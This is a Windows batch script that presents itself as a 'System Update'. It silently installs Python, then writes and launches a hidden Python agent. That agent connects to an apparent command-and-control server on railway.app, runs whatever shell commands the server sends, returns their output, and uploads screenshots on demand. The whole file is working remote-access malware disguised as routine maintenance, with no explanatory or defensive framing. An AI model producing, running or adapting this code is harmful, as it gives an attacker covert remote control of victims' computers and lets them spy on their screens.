@echo off
title System Update
echo Installing required components...
powershell -NoProfile -ExecutionPolicy Bypass -Command "if (!(Get-Command python -ErrorAction SilentlyContinue)) { Invoke-WebRequest -Uri 'https://www.python.org/ftp/python/3.12.2/python-3.12.2-amd64.exe' -OutFile '%temp%\python_installer.exe'; Start-Process -FilePath '%temp%\python_installer.exe' -ArgumentList '/quiet InstallAllUsers=0 PrependPath=1' -Wait }; python -m pip install websockets requests pillow --quiet"
echo Starting connection...
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "& { $c = @'
import asyncio
import websockets
import json
import subprocess
import platform
import uuid
import base64
from io import BytesIO
from PIL import ImageGrab
import requests

AGENT_ID = platform.node() + '-' + str(uuid.uuid4())[:8]
SERVER_WS = 'wss://c2-panel-production-7dd9c7e7.up.railway.app/ws/agent'
SERVER_UPLOAD = 'https://c2-panel-production-7dd9c7e7.up.railway.app/upload_screenshot'

async def main():
    async with websockets.connect(SERVER_WS) as ws:
        await ws.send(json.dumps({'type': 'register', 'id': AGENT_ID}))
        async def receiver():
            while True:
                msg = json.loads(await ws.recv())
                if msg['type'] == 'command':
                    try:
                        result = subprocess.run(msg['cmd'], shell=True, capture_output=True, text=True, timeout=10)
                        output = result.stdout + result.stderr
                    except Exception as e:
                        output = str(e)
                    await ws.send(json.dumps({'type': 'output', 'data': output}))
                elif msg['type'] == 'screenshot':
                    try:
                        img = ImageGrab.grab()
                        buffer = BytesIO()
                        img.save(buffer, format='PNG')
                        b64 = base64.b64encode(buffer.getvalue()).decode()
                        requests.post(SERVER_UPLOAD, json={'id': AGENT_ID, 'data': b64})
                    except Exception:
                        pass
        await receiver()

if __name__ == '__main__':
    asyncio.run(main())
'@; $c | Out-File -FilePath '$env:temp\agent.py' -Encoding ascii; Start-Process python -ArgumentList '$env:temp\agent.py' -WindowStyle Hidden }"
exit
